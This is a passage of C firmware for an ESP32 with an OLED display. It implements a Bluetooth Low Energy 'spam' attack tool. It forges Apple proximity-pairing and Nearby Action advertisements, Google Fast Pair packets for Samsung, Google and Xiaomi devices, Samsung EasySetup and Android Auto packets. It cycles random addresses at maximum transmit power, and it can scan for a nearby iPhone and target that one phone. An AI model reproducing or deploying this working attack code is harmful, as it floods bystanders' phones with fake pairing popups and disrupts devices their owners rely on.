    {0xAA1FE1, "ClownMaster"},
    {0x7C6CDB, "Obama"},
    {0x005EF9, "Ryanair"},
    {0xE2106F, "FBI"},
    {0xB37A62, "Tesla"},
};

static const fastpair_model_t s_samsung_models[] = {
    {0x0577B1, "Galaxy S23 Ultra"},
    {0x05A9BC, "Galaxy S20+"},
    {0x06AE20, "Galaxy S21 5G"},
    {0x89BAD5, "Galaxy A23 5G"},
    {0x8D16EA, "Galaxy M14 5G"},
    {0x8E1996, "Galaxy A24 5g"},
    {0x915CFA, "Galaxy A14"},
    {0x99F098, "Galaxy S22 Ultra"},
    {0x9D7D42, "Galaxy S20"},
    {0xA8CAAD, "Galaxy F04"},
    {0xE4E457, "Galaxy S20 5G"},
};

static const fastpair_model_t s_google_models[] = {
    {0x00000B, "Google Gphones"},
    {0x0B0000, "Google Gphones 2"},
    {0x0C0000, "Google Gphones 3"},
    {0x000009, "Test Android TV"},
    {0x090000, "Test Android TV 2"},
    {0x00000C, "Google Gphones Transfer"},
    {0x00000F, "Google Pixel Buds A-Series"},
    {0x92BBBD, "Pixel Buds"},
    {0x000006, "Google Pixel Buds"},
    {0x060000, "Google Pixel Buds 2"},
    {0x0582FD, "Pixel Buds"},
    {0x07F426, "Nest Hub Max"},
    {0x6B1C64, "Pixel Buds"},
    {0x8B66AB, "Pixel Buds A-Series"},
    {0x8D5B67, "Pixel 90c"},
    {0x989D0A, "Set up your new Pixel 2"},
    {0x9ADB11, "Pixel Buds Pro"},
    {0xC8E228, "Pixel Buds Pro"},
    {0xD87A3E, "Pixel Buds Pro"},
    {0xE64CC6, "Set up your new Pixel 3 XL"},
    {0x567679, "Pixel Buds Pro"},
    {0x30018E, "Google Pixel Buds Pro 2"},
};

static const fastpair_model_t s_xiaomi_models[] = {
    {0xC8C641, "Redmi Buds 4 Lite"},
    {0xD90617, "Redmi Buds 4 Active"},
    {0xDEEA86, "Xiaomi Buds 4 Pro"},
    {0xE6E8B8, "POCO Pods"},
    {0x612907, "Redmi Buds 4 Lite"},
    {0xAE3989, "Xiaomi Redmi Buds 5 Pro"},
    {0x2B677D, "Xiaomi Redmi Buds 5"},
};

#define GOOGLE_COUNT ((int)(sizeof(s_google_models) / sizeof(s_google_models[0])))
#define XIAOMI_COUNT ((int)(sizeof(s_xiaomi_models) / sizeof(s_xiaomi_models[0])))

static const fastpair_model_t s_auto_models[] = {
    {0x000007, "Android Auto"},
    {0x070000, "Android Auto 2"},
};

#define ANDROID_COUNT ((int)BLE_ANDROID_COUNT)
#define AUTO_COUNT ((int)BLE_AUTO_COUNT)

#define BLE_MENU_ITEMS 3
#define BLE_PICK_MAX 12
#define BLE_SCAN_MS 15000

typedef struct {
    ble_addr_t addr;
    int8_t rssi;
    char name[16];
} ble_candidate_t;

static ble_spam_mode_t s_mode;
static ble_view_t s_view;
static volatile bool s_run;
static volatile bool s_paused;
static volatile bool s_ble_ready;
static bool s_init_failed;
static bool s_ble_started;
static TaskHandle_t s_task;
static portMUX_TYPE s_mux = portMUX_INITIALIZER_UNLOCKED;
static volatile uint32_t s_count;
static volatile uint32_t s_errors;
static char s_name[24];
static int64_t s_last_draw_ms;
static int s_phase;
static int s_menu_sel;
static int s_menu_top;
static int s_pick_sel;
static int s_pick_top;
static volatile bool s_scanning;
static volatile bool s_scan_done;
static volatile bool s_scan_pending;
static ble_candidate_t s_cands[BLE_PICK_MAX];
static volatile int s_cand_count;
static volatile bool s_targeted;
static bool s_target_valid;
static ble_addr_t s_target_addr;
static uint32_t s_action_pos;
static uint32_t s_pp_pos;
static uint32_t s_apple_mix;
static uint32_t s_fp_pos;
static uint32_t s_ss_pos;

static const struct ble_gap_adv_params s_adv_params = {
    .conn_mode = BLE_GAP_CONN_MODE_UND,
    .disc_mode = BLE_GAP_DISC_MODE_GEN,
    .itvl_min = 0x20,
    .itvl_max = 0x20,
    .channel_map = 7,
};

static const char *const s_menu_labels[BLE_MENU_ITEMS] = {
    "Spam All Apple",
    "Spam All iPhones",
    "Spam Apple+iPhone",
};

static const char *mode_title(void)
{
    if (s_mode == BLE_MODE_APPLE) {
        return "Apple Spam";
    }
    if (s_mode == BLE_MODE_IPHONE) {
        return s_targeted ? "iPhone Target" : "iPhone Spam";
    }
    if (s_mode == BLE_MODE_FUSED) {
        return "Apple + iPhone";
    }
    if (s_mode == BLE_MODE_ANDROID) {
        return "Samsung Spam";
    }
    if (s_mode == BLE_MODE_ANDROID_ALL) {
        return "All Androids";
    }
    if (s_mode == BLE_MODE_GOOGLE) {
        return "Google Spam";
    }
    if (s_mode == BLE_MODE_XIAOMI) {
        return "Xiaomi Spam";
    }
    return "Android Auto";
}

static void inc_errors(void)
{
    portENTER_CRITICAL(&s_mux);
    s_errors++;
    portEXIT_CRITICAL(&s_mux);
}

static void publish_payload(const char *name)
{
    portENTER_CRITICAL(&s_mux);
    s_count++;
    strncpy(s_name, name, sizeof(s_name) - 1);
    s_name[sizeof(s_name) - 1] = '\0';
    portEXIT_CRITICAL(&s_mux);
}

static int build_apple_proximity_pair_model(const apple_model_t *m, uint8_t prefix,
                                           uint8_t *out, char *name, size_t name_len)
{
    out[0] = 0x1e;
    out[1] = 0xff;
    out[2] = 0x4c;
    out[3] = 0x00;
    out[4] = 0x07;
    out[5] = 0x19;
    out[6] = prefix;
    out[7] = (uint8_t)(m->device_id >> 8);
    out[8] = (uint8_t)(m->device_id & 0xff);
    out[9] = 0x55;
    esp_fill_random(&out[10], 3);
    out[13] = 0x00;
    out[14] = 0x00;
    esp_fill_random(&out[15], 16);

    snprintf(name, name_len, "%s", m->name);
    return 31;
}

static int build_apple_proximity_pair(uint8_t *out, char *name, size_t name_len)
{
    const uint32_t mi = esp_random() % BLE_APPLE_COUNT;
    return build_apple_proximity_pair_model(&s_apple_models[mi], 0x07, out, name, name_len);
}

static int build_nearby_action_packet(uint8_t action, uint8_t flags, const char *label,
                                      uint8_t *out, char *name, size_t name_len)
{
    int i = 0;

    out[i++] = 0x02;
    out[i++] = 0x01;
    out[i++] = 0x06;
    out[i++] = 0x0a;
    out[i++] = 0xff;
    out[i++] = 0x4c;
    out[i++] = 0x00;
    out[i++] = 0x0f;
    out[i++] = 0x05;
    out[i++] = flags;
    out[i++] = action;
    esp_fill_random(&out[i], 3);
    i += 3;

    snprintf(name, name_len, "%s", label);
    return i;
}

typedef struct {
    uint8_t code;
    const char *label;
} apple_action_t;

static const apple_action_t s_apple_actions[] = {
    {0x13, "AppleTV AutoFill"},
    {0x24, "Apple Vision Pro"},
    {0x05, "Apple Watch"},
    {0x27, "AppleTV Connecting"},
    {0x20, "Join This AppleTV?"},
    {0x19, "AppleTV Audio Sync"},
    {0x1e, "TV Color Balance"},
    {0x09, "Setup New iPhone"},
    {0x2f, "Connect to Device"},
    {0x02, "Transfer Number"},
    {0x0b, "HomePod Setup"},
    {0x01, "Setup New AppleTV"},
    {0x06, "Pair AppleTV"},
    {0x0d, "HomeKit AppleTV"},
    {0x2b, "AppleID for AppleTV?"},
};

static const apple_action_t s_popup_actions[] = {
    {0x24, "Apple Vision Pro"},
    {0x09, "Setup New iPhone"},
    {0x13, "AppleTV AutoFill"},
    {0x27, "AppleTV Connecting"},
    {0x20, "Join This AppleTV?"},
    {0x19, "AppleTV Audio Sync"},
    {0x1e, "TV Color Balance"},
    {0x01, "Setup New AppleTV"},
    {0x06, "Pair AppleTV"},
    {0x0d, "HomeKit AppleTV"},
    {0x2b, "AppleID for AppleTV?"},
    {0x0e, "AppleTV Keyboard"},
    {0x2c, "Vision Pro Setup"},
    {0x2e, "Unlock Apple Watch"},
    {0x25, "AirDrop Sidecar"},
    {0x21, "Software Update"},
    {0x47, "HomePod Setup"},
    {0x05, "Apple Watch"},
    {0x02, "Transfer Number"},
    {0x0b, "Speaker Setup"},
    {0x2f, "Connect to Device"},
};

typedef struct {
    uint8_t code;
    const char *label;
} apple_setup_t;

static const apple_setup_t s_apple_setups[] = {
    {0x01, "AppleTV Setup"},
    {0x02, "Transfer Number"},
    {0x06, "AppleTV Pair"},
    {0x09, "Setup New Phone"},
    {0x0b, "Homepod Setup"},
    {0x0d, "AppleTV Homekit"},
    {0x13, "AppleTV Keyboard"},
    {0x1e, "TV Color Balance"},
    {0x20, "AppleTV New User"},
    {0x24, "Vision Pro"},
    {0x27, "AppleTV Connecting"},
    {0x2b, "AppleTV AppleID"},
    {0xc0, "AppleTV Audio Sync"},
};

static int build_action_payload(const apple_action_t *actions, size_t count,
                                uint8_t *out, char *name, size_t name_len)
{
    const apple_action_t *a = &actions[esp_random() % count];
    uint8_t flags = 0xc0;
    if (a->code == 0x20 && (esp_random() & 1)) {
        flags = 0xbf;
    } else if (a->code == 0x09 && (esp_random() & 1)) {
        flags = 0x40;
    }
    return build_nearby_action_packet(a->code, flags, a->label, out, name, name_len);
}

static int build_action_entry(const apple_action_t *a, uint8_t *out, char *name, size_t name_len)
{
    uint8_t flags = 0xc0;
    if (a->code == 0x20 && (esp_random() & 1)) {
        flags = 0xbf;
    } else if (a->code == 0x09 && (esp_random() & 1)) {
        flags = 0x40;
    }
    return build_nearby_action_packet(a->code, flags, a->label, out, name, name_len);
}

static int build_apple_nearby_action(uint8_t *out, char *name, size_t name_len)
{
    return build_action_payload(s_apple_actions, sizeof(s_apple_actions) / sizeof(s_apple_actions[0]),
                                out, name, name_len);
}

static int build_iphone_payload(uint8_t *out, char *name, size_t name_len)
{
    return build_action_payload(s_popup_actions, sizeof(s_popup_actions) / sizeof(s_popup_actions[0]),
                                out, name, name_len);
}

static int build_apple_payload(uint8_t *out, char *name, size_t name_len)
{
    return build_apple_proximity_pair(out, name, name_len);
}

static int build_fastpair_list(const fastpair_model_t *models, int count,
                               uint8_t *out, char *name, size_t name_len)
{
    const fastpair_model_t *m = &models[esp_random() % (uint32_t)count];
    uint32_t model = m->model;
    out[0] = 2;
    out[1] = 0x01;
    out[2] = 0x06;
    out[3] = 3;
    out[4] = 0x03;
    out[5] = 0x2c;
    out[6] = 0xfe;
    out[7] = 6;
    out[8] = 0x16;
    out[9] = 0x2c;
    out[10] = 0xfe;
    out[11] = (uint8_t)((model >> 16) & 0xff);
    out[12] = (uint8_t)((model >> 8) & 0xff);
    out[13] = (uint8_t)(model & 0xff);
    out[14] = 2;
    out[15] = 0x0a;
    out[16] = (uint8_t)((int)(esp_random() % 121) - 100);
    snprintf(name, name_len, "%s", m->name);
    return 17;
}

static int build_fastpair_payload(ble_spam_mode_t mode, uint8_t *out, char *name, size_t name_len)
{
    if (mode == BLE_MODE_AUTO) {
        return build_fastpair_list(s_auto_models, AUTO_COUNT, out, name, name_len);
    }
    return build_fastpair_list(s_android_models, ANDROID_COUNT, out, name, name_len);
}

static int build_android_auto_payload(uint8_t *out, char *name, size_t name_len)
{
    const bool second = (esp_random() & 1) != 0;
    const uint32_t model = second ? 0x070000 : 0x000007;
    out[0] = 2;
    out[1] = 0x01;
    out[2] = 0x06;
    out[3] = 3;
    out[4] = 0x03;
    out[5] = 0x2c;
    out[6] = 0xfe;
    out[7] = 6;
    out[8] = 0x16;
    out[9] = 0x2c;
    out[10] = 0xfe;
    out[11] = (uint8_t)((model >> 16) & 0xff);
    out[12] = (uint8_t)((model >> 8) & 0xff);
    out[13] = (uint8_t)(model & 0xff);
    out[14] = 2;
    out[15] = 0x0a;
    out[16] = (uint8_t)((int)(esp_random() % 121) - 100);
    snprintf(name, name_len, "%s", second ? "Android Auto 2" : "Android Auto");
    return 17;
}

static int build_samsung_easysetup(uint8_t *out, char *name, size_t name_len, uint32_t pos)
{
    static const uint8_t watch_models[] = {
        0x1A, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08, 0x09,
        0x0A, 0x0B, 0x0C, 0x11, 0x12, 0x13, 0x14, 0x15, 0x16, 0x17,
        0x18, 0xE4, 0xE5, 0x1B, 0x1C, 0x1D, 0x1E, 0x20, 0xEC, 0xEF,
        0x21, 0x22, 0x23, 0x24, 0x25, 0x26, 0x27, 0x28, 0x29, 0x2A,
        0x30, 0x31, 0x32, 0x33, 0x34, 0x35, 0x40, 0x41, 0x42, 0x60,
        0x61, 0x62,
    };
    (void)pos;
    const uint8_t model = watch_models[esp_random() % (sizeof(watch_models) / sizeof(watch_models[0]))];
    uint8_t i = 0;

    out[i++] = 14;
    out[i++] = 0xFF;
    out[i++] = 0x75;
    out[i++] = 0x00;
    out[i++] = 0x01;
    out[i++] = 0x00;
    out[i++] = 0x02;
    out[i++] = 0x00;
    out[i++] = 0x01;
    out[i++] = 0x01;
    out[i++] = 0xFF;
    out[i++] = 0x00;
    out[i++] = 0x00;
    out[i++] = 0x43;
    out[i++] = model;
    snprintf(name, name_len, "Galaxy Watch");
    return i;
}

#define IPHONE_ACTION_COUNT (sizeof(s_popup_actions) / sizeof(s_popup_actions[0]))
#define IPHONE_SETUP_COUNT (sizeof(s_apple_setups) / sizeof(s_apple_setups[0]))

static int build_apple_setup23(const apple_setup_t *st,
                               uint8_t *out, char *name, size_t name_len)
{
    static const uint8_t prefix[] = {
        0x16, 0xff, 0x4c, 0x00, 0x04, 0x04, 0x2a, 0x00,
        0x00, 0x00, 0x0f, 0x05, 0xc1,
    };
    static const uint8_t suffix[] = {
        0x60, 0x4c, 0x95, 0x00, 0x00, 0x10, 0x00, 0x00, 0x00,
    };
    memcpy(out, prefix, sizeof(prefix));
    out[13] = st->code;
    memcpy(out + 14, suffix, sizeof(suffix));
    snprintf(name, name_len, "%s", st->label);
    return 23;
}

static int build_iphone_cycle(uint8_t *out, char *name, size_t name_len)
{
    static uint32_t s_iphone_pos;
    const uint32_t pair_count = (uint32_t)BLE_APPLE_COUNT * 2;
    const uint32_t total = pair_count + (uint32_t)IPHONE_ACTION_COUNT + (uint32_t)IPHONE_SETUP_COUNT;
    const uint32_t pos = s_iphone_pos++ % total;

    if (pos < pair_count) {
        const uint32_t mi = pos / 2;
        const uint8_t prefix = (pos & 1) ? 0x01 : 0x07;
        return build_apple_proximity_pair_model(&s_apple_models[mi], prefix, out, name, name_len);
    }
    if (pos < pair_count + IPHONE_ACTION_COUNT) {
        return build_action_entry(&s_popup_actions[pos - pair_count], out, name, name_len);
    }
    return build_apple_setup23(&s_apple_setups[pos - pair_count - IPHONE_ACTION_COUNT],
                               out, name, name_len);
}

static int build_payload(ble_spam_mode_t mode, uint8_t *out, char *name, size_t name_len)
{
    if (mode == BLE_MODE_APPLE) {
        return build_apple_payload(out, name, name_len);
    }
    if (mode == BLE_MODE_IPHONE) {
        return build_iphone_cycle(out, name, name_len);
    }
    if (mode == BLE_MODE_FUSED) {
        if (esp_random() & 1) {
            return build_apple_payload(out, name, name_len);
        }
        return build_iphone_payload(out, name, name_len);
    }
    if (mode == BLE_MODE_ANDROID) {
        if ((esp_random() % 4) == 0) {
            return build_fastpair_list(s_samsung_models, SAMSUNG_FP_COUNT, out, name, name_len);
        }
        return build_samsung_easysetup(out, name, name_len, s_ss_pos++);
    }
    if (mode == BLE_MODE_ANDROID_ALL) {
        if (esp_random() & 1) {
            return build_samsung_easysetup(out, name, name_len, s_ss_pos++);
        }
        return build_fastpair_payload(BLE_MODE_ANDROID, out, name, name_len);
    }
    if (mode == BLE_MODE_AUTO) {
        return build_android_auto_payload(out, name, name_len);
    }
    if (mode == BLE_MODE_GOOGLE) {
        return build_fastpair_list(s_google_models, GOOGLE_COUNT, out, name, name_len);
    }
    if (mode == BLE_MODE_XIAOMI) {
        return build_fastpair_list(s_xiaomi_models, XIAOMI_COUNT, out, name, name_len);
    }
    return build_fastpair_payload(mode, out, name, name_len);
}

static int set_random_addr(void)
{
    ble_addr_t addr;
    int rc = ble_hs_id_gen_rnd(0, &addr);
    if (rc != 0) {
        return rc;
    }
    return ble_hs_id_set_rnd(addr.val);
}

static void apply_max_tx_power(void)
{
    esp_err_t err = esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P20);
    if (err != ESP_OK) {
        ESP_LOGW(TAG, "tx power set failed: %s", esp_err_to_name(err));
    }
}

static void spam_task(void *arg)
{
    (void)arg;
    bool adv_on = false;
    bool targeted = s_targeted;
    bool wl_set = false;
    ble_addr_t target = s_target_addr;
    uint8_t payload[31];
    char name[24];
    static const uint8_t adv_flags[] = {0x02, 0x01, 0x06};
    const bool fixed_addr = targeted;
    bool addr_set = false;

    while (s_run) {
        if (!s_ble_ready || s_paused) {
            if (adv_on) {
                ble_gap_adv_stop();
                adv_on = false;
            }
            vTaskDelay(pdMS_TO_TICKS(20));
            continue;
        }

        if (targeted && !wl_set) {
            int rc = ble_gap_wl_set(&target, 1);
            if (rc != 0) {
                inc_errors();
                ESP_LOGW(TAG, "wl set failed: %d", rc);
                vTaskDelay(pdMS_TO_TICKS(100));
                continue;
            }
            wl_set = true;
        }

        if (adv_on) {
            int rc = ble_gap_adv_stop();
            if (rc != 0 && rc != BLE_HS_EALREADY) {
                inc_errors();
            }
            adv_on = false;
        }

        int len;
        if (targeted) {
            len = build_iphone_payload(payload, name, sizeof(name));
        } else {
            len = build_payload(s_mode, payload, name, sizeof(name));
        }

        int rc = 0;
        if (!fixed_addr || !addr_set) {
            rc = set_random_addr();
            if (rc == 0) {
                addr_set = true;
            }
        }
        struct ble_gap_adv_params params = s_adv_params;
        if (rc == 0 && targeted) {
            rc = ble_gap_adv_set_data(adv_flags, sizeof(adv_flags));
            if (rc == 0) {
                rc = ble_gap_adv_rsp_set_data(payload, len);
            }
            params.conn_mode = BLE_GAP_CONN_MODE_NON;
            params.disc_mode = BLE_GAP_DISC_MODE_GEN;
            params.filter_policy = BLE_HCI_ADV_FILT_SCAN;
        } else if (rc == 0) {
            rc = ble_gap_adv_set_data(payload, len);
            if (rc == 0) {
                rc = ble_gap_adv_rsp_set_data(NULL, 0);
            }
        }
        if (rc == 0) {
            rc = ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, NULL, BLE_HS_FOREVER,
                                   &params, NULL, NULL);
        }
        if (rc == 0) {
            adv_on = true;
            publish_payload(name);
        } else {
            inc_errors();
            ESP_LOGW(TAG, "adv failed: %d", rc);
        }

        uint32_t dwell_ms = BLE_PAYLOAD_MS;
        if (targeted) {
            dwell_ms = 100;
        } else if (s_mode == BLE_MODE_IPHONE) {
            dwell_ms = 75;
        } else if (s_mode == BLE_MODE_APPLE) {
            dwell_ms = 50;
        } else if (s_mode == BLE_MODE_ANDROID || s_mode == BLE_MODE_ANDROID_ALL || s_mode == BLE_MODE_GOOGLE || s_mode == BLE_MODE_XIAOMI) {
            dwell_ms = 100;
        } else if (s_mode == BLE_MODE_AUTO) {
            dwell_ms = 400;
        } else if (s_mode == BLE_MODE_FUSED) {
            dwell_ms = 75;
        }
        vTaskDelay(pdMS_TO_TICKS(dwell_ms));
    }

    if (adv_on) {
        ble_gap_adv_stop();
    }
    s_task = NULL;
    vTaskDelete(NULL);
}

static void ble_on_reset(int reason)
{
    s_ble_ready = false;
    ESP_LOGW(TAG, "NimBLE reset: %d", reason);
}

static void ble_on_sync(void)
{
    s_ble_ready = true;
    ESP_LOGI(TAG, "NimBLE synced");
}

static void ble_host_task(void *param)
{
    (void)param;
    nimble_port_run();
    nimble_port_freertos_deinit();
}

static bool ble_stack_start(void)
{
    if (s_ble_started) {
        return true;
    }
    esp_log_level_set("NimBLE", ESP_LOG_WARN);
    esp_err_t err = nimble_port_init();
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "nimble init failed: %s", esp_err_to_name(err));
        return false;
    }
    ble_hs_cfg.reset_cb = ble_on_reset;
    ble_hs_cfg.sync_cb = ble_on_sync;
    ble_hs_cfg.store_status_cb = ble_store_util_status_rr;
    ble_store_config_init();
    nimble_port_freertos_init(ble_host_task);
    apply_max_tx_power();
    s_ble_started = true;
    return true;
}

static void draw_menu(void)
{
    ssd1306_clear();
    ui_header("Apple Spam");

    if (s_init_failed) {
        ui_center(26, "BLE init failed");
        ui_footer_back("");
        ssd1306_flush();
        return;
    }

    const int visible = 5;
    if (s_menu_sel < s_menu_top) {
        s_menu_top = s_menu_sel;
    }
    if (s_menu_sel >= s_menu_top + visible) {
        s_menu_top = s_menu_sel - visible + 1;
    }
    if (s_menu_top > BLE_MENU_ITEMS - visible) {
        s_menu_top = BLE_MENU_ITEMS - visible;
        if (s_menu_top < 0) {
            s_menu_top = 0;
        }
    }

    int start_y = 13 + ((BLE_MENU_ITEMS < visible) ? ((visible - BLE_MENU_ITEMS) * 8) / 2 : 0);
    for (int r = 0; r < visible; r++) {
        int idx = s_menu_top + r;
        if (idx >= BLE_MENU_ITEMS) {
            break;
        }
        int y = start_y + r * 8;
        if (idx == s_menu_sel) {
            ui_fill_round_rect(0, y - 1, OLED_WIDTH, 9);
            ssd1306_draw_text(4, y, s_menu_labels[idx], false);
        } else {
            ssd1306_draw_text(4, y, s_menu_labels[idx], true);
        }
    }
    ui_footer_back("OK:start");
    ssd1306_flush();
}

static void parse_scan_data(const uint8_t *data, uint8_t len, bool *nearby, char *name, size_t name_len)
{
    *nearby = false;
    name[0] = '\0';
    int i = 0;

    while (i + 1 < (int)len) {
        uint8_t l = data[i];
        if (l == 0 || i + 1 + l > (int)len) {
            break;
        }
        uint8_t type = data[i + 1];
        const uint8_t *v = &data[i + 2];
        int vl = l - 1;

        if (type == 0xff && vl >= 3 && v[0] == 0x4c && v[1] == 0x00 && v[2] == 0x10) {
            *nearby = true;
        }
        if ((type == 0x09 || type == 0x08) && vl > 0) {
            int n = vl;
            if (n > (int)name_len - 1) {
                n = (int)name_len - 1;
            }
            for (int j = 0; j < n; j++) {
                uint8_t c = v[j];
                name[j] = (c >= 0x20 && c < 0x7f) ? (char)c : '?';
            }
            name[n] = '\0';
        }
        i += 1 + l;
    }
}

static void sort_candidates(void)
{
    for (int i = 1; i < s_cand_count; i++) {
        ble_candidate_t key = s_cands[i];
        int j = i - 1;
        while (j >= 0 && s_cands[j].rssi < key.rssi) {
            s_cands[j + 1] = s_cands[j];
            j--;
        }
        s_cands[j + 1] = key;
    }
}

static int ble_scan_event(struct ble_gap_event *event, void *arg)
{
    (void)arg;

    if (event->type == BLE_GAP_EVENT_DISC) {
        const struct ble_gap_disc_desc *d = &event->disc;
        bool nearby = false;
        char name[16];

        parse_scan_data(d->data, d->length_data, &nearby, name, sizeof(name));
        if (!nearby && name[0] == '\0') {
            return 0;
        }

        portENTER_CRITICAL(&s_mux);
        int idx = -1;
        for (int i = 0; i < s_cand_count; i++) {
            if (memcmp(s_cands[i].addr.val, d->addr.val, sizeof(s_cands[i].addr.val)) == 0) {
                idx = i;
                break;
            }
        }
        if (idx < 0 && nearby && s_cand_count < BLE_PICK_MAX) {
            idx = s_cand_count++;
            memset(&s_cands[idx], 0, sizeof(s_cands[idx]));
            s_cands[idx].addr = d->addr;
            s_cands[idx].rssi = d->rssi;
            if (name[0]) {
                strncpy(s_cands[idx].name, name, sizeof(s_cands[idx].name) - 1);
            }
        } else if (idx >= 0) {
            if (d->rssi != 127) {
                s_cands[idx].rssi = d->rssi;
            }
            if (name[0] && s_cands[idx].name[0] == '\0') {
                strncpy(s_cands[idx].name, name, sizeof(s_cands[idx].name) - 1);
            }
        }
        portEXIT_CRITICAL(&s_mux);
        return 0;
    }
    if (event->type == BLE_GAP_EVENT_DISC_COMPLETE) {
        portENTER_CRITICAL(&s_mux);
        sort_candidates();
        portEXIT_CRITICAL(&s_mux);
        s_scanning = false;
        s_scan_done = true;
    }
    return 0;
}

static void begin_scan(void)
{
    if (!s_ble_ready) {
        s_scan_pending = true;
        return;
    }
    s_scan_pending = false;
    if (set_random_addr() != 0) {
        s_scan_done = true;
        return;
    }

    struct ble_gap_disc_params dp;
    memset(&dp, 0, sizeof(dp));
    dp.itvl = 0x50;
    dp.window = 0x30;
    dp.filter_policy = 0;
    dp.limited = 0;
    dp.passive = 0;
    dp.filter_duplicates = 0;

    s_scanning = true;
    s_scan_done = false;
    int rc = ble_gap_disc(BLE_OWN_ADDR_RANDOM, BLE_SCAN_MS, &dp, ble_scan_event, NULL);
    if (rc != 0) {
        s_scanning = false;
        s_scan_done = true;
        ESP_LOGW(TAG, "scan failed: %d", rc);
    }
}

static void format_candidate_line(const ble_candidate_t *c, int idx, char *out, size_t outlen)
{
    char label[16];
    if (c->name[0]) {
        snprintf(label, sizeof(label), "%.10s", c->name);
    } else {
        snprintf(label, sizeof(label), "iPhone %d", (idx % 99) + 1);
    }
    snprintf(out, outlen, "%d %s %ddB", idx + 1, label, (int)c->rssi);
}

static void draw_pick(void)
{
    int count;
    ble_candidate_t cands[BLE_PICK_MAX];
    bool scanning = s_scanning;
    bool done = s_scan_done;

    portENTER_CRITICAL(&s_mux);
    count = s_cand_count;
    if (count > BLE_PICK_MAX) {
        count = BLE_PICK_MAX;
    }
    if (count > 0) {
        memcpy(cands, s_cands, (size_t)count * sizeof(cands[0]));
    }
    portEXIT_CRITICAL(&s_mux);

    ssd1306_clear();
    ui_header("Pick iPhone");
    if (scanning) {
        ssd1306_draw_text(OLED_WIDTH - ssd1306_text_width("Scan") - 4, 2, "Scan", true);
    }

    if (count == 0) {
        ui_center(24, done ? "No Apple devices" : "Scanning BLE...");
        ui_footer_back("Hold:exit");
        ssd1306_flush();
        return;
    }

    const int visible = 5;
    if (s_pick_sel < 0) {
        s_pick_sel = 0;
    }
    if (s_pick_sel >= count) {
        s_pick_sel = count - 1;
    }
    if (s_pick_sel < s_pick_top) {
        s_pick_top = s_pick_sel;
    }
    if (s_pick_sel >= s_pick_top + visible) {
        s_pick_top = s_pick_sel - visible + 1;
    }
    if (s_pick_top > count - visible) {
        s_pick_top = count - visible;
        if (s_pick_top < 0) {
            s_pick_top = 0;
        }
    }

    for (int r = 0; r < visible; r++) {
        int idx = s_pick_top + r;
        if (idx >= count) {
            break;
        }
        int y = 13 + r * 8;
        char line[24];
        format_candidate_line(&cands[idx], idx, line, sizeof(line));
        if (idx == s_pick_sel) {
            ssd1306_fill_rect(0, y - 1, OLED_WIDTH, 9, true);
            ssd1306_draw_text(4, y, line, false);
        } else {
            ssd1306_draw_text(4, y, line, true);
        }
    }
    ui_footer_back("OK:spam");
    ssd1306_flush();
}

static void draw_status(void)
{
    char line[40];
    uint32_t count;
    uint32_t errors;
    char name[24];

    portENTER_CRITICAL(&s_mux);
    count = s_count;
    errors = s_errors;
    memcpy(name, s_name, sizeof(name));
    portEXIT_CRITICAL(&s_mux);

    ssd1306_clear();
    ui_header(mode_title());

    if (s_init_failed) {
        ui_center(28, "BLE init failed");
        ui_footer_back("");
        ssd1306_flush();
        return;
    }
    if (!s_ble_ready) {
        ui_center(28, "Starting BLE...");
        ui_footer_back("OK:pause");
        ssd1306_flush();
        return;
    }

    snprintf(line, sizeof(line), "%05lu", (unsigned long)count);
    ui_big_center(14, line);
    snprintf(line, sizeof(line), "%.19s", name[0] ? name : "-");
    ui_text(4, 32, line);

    if (errors > 0) {
        snprintf(line, sizeof(line), "E:%lu", (unsigned long)errors);
        ssd1306_draw_text(OLED_WIDTH - ssd1306_text_width(line) - 2, 2, line, true);
    }

    if (s_paused) {
        if ((s_phase % 2) == 0) {
            const char *txt = "PAUSED";
            int w = ssd1306_text_width(txt) + 12;
            int x = (OLED_WIDTH - w) / 2;
            ui_fill_round_rect(x, 41, w, 10);
            ssd1306_draw_text(x + 6, 43, txt, false);
        }
    } else {
        ui_center(43, "Spamming");
    }
    ui_footer_back("OK:pause");
    ssd1306_flush();
}

static void start_spam(ble_spam_mode_t mode, bool targeted, const ble_addr_t *target)
{
    s_mode = mode;
    s_targeted = targeted && target != NULL;
    s_target_valid = s_targeted;
    if (s_target_valid) {
        s_target_addr = *target;
    }
    s_paused = false;
    s_count = 0;
    s_errors = 0;
    s_name[0] = '\0';
    s_phase = 0;
    s_last_draw_ms = 0;
    s_action_pos = 0;
    s_pp_pos = 0;
    s_apple_mix = 0;
    s_fp_pos = 0;
    s_ss_pos = 0;
    s_view = BLE_VIEW_SPAM;

    draw_status();

    s_run = true;
    if (xTaskCreate(spam_task, "ble_spam", 4096, NULL, 5, &s_task) != pdPASS) {
        s_run = false;
        s_task = NULL;
        s_init_failed = true;
        draw_status();
    }
}

static void start_pick(void)
{
    portENTER_CRITICAL(&s_mux);
    s_cand_count = 0;
    memset(s_cands, 0, sizeof(s_cands));
    portEXIT_CRITICAL(&s_mux);

    s_pick_sel = 0;
    s_pick_top = 0;
    s_scanning = false;
    s_scan_done = false;
    s_scan_pending = false;
    s_paused = false;
    s_view = BLE_VIEW_PICK;
    s_last_draw_ms = 0;

    begin_scan();
    draw_pick();
}

static void pick_selected(void)
{
    ble_addr_t addr;
    bool valid = false;

    portENTER_CRITICAL(&s_mux);
    if (s_pick_sel >= 0 && s_pick_sel < s_cand_count) {
        addr = s_cands[s_pick_sel].addr;
        valid = true;
    }
    portEXIT_CRITICAL(&s_mux);

    if (!valid) {
        return;
    }
    if (s_scanning) {
        ble_gap_disc_cancel();
        s_scanning = false;
        s_scan_done = true;
    }
    s_scan_pending = false;
    start_spam(BLE_MODE_IPHONE, true, &addr);
}

static void ble_enter(void)
{
    s_view = BLE_VIEW_MENU;
    s_menu_sel = 0;
    s_menu_top = 0;
    s_paused = false;
    s_init_failed = false;
    s_count = 0;
    s_errors = 0;
    s_name[0] = '\0';
    s_phase = 0;
    s_last_draw_ms = 0;
    s_scanning = false;
    s_scan_done = false;
    s_scan_pending = false;
    s_targeted = false;
    s_target_valid = false;
    portENTER_CRITICAL(&s_mux);
    s_cand_count = 0;
    portEXIT_CRITICAL(&s_mux);

    if (!ble_stack_start()) {
        s_init_failed = true;
    }
    draw_menu();
}

static void on_leave(void)
{
    s_scan_pending = false;
    if (s_scanning) {
        ble_gap_disc_cancel();
        s_scanning = false;
        s_scan_done = true;
    }
    s_run = false;
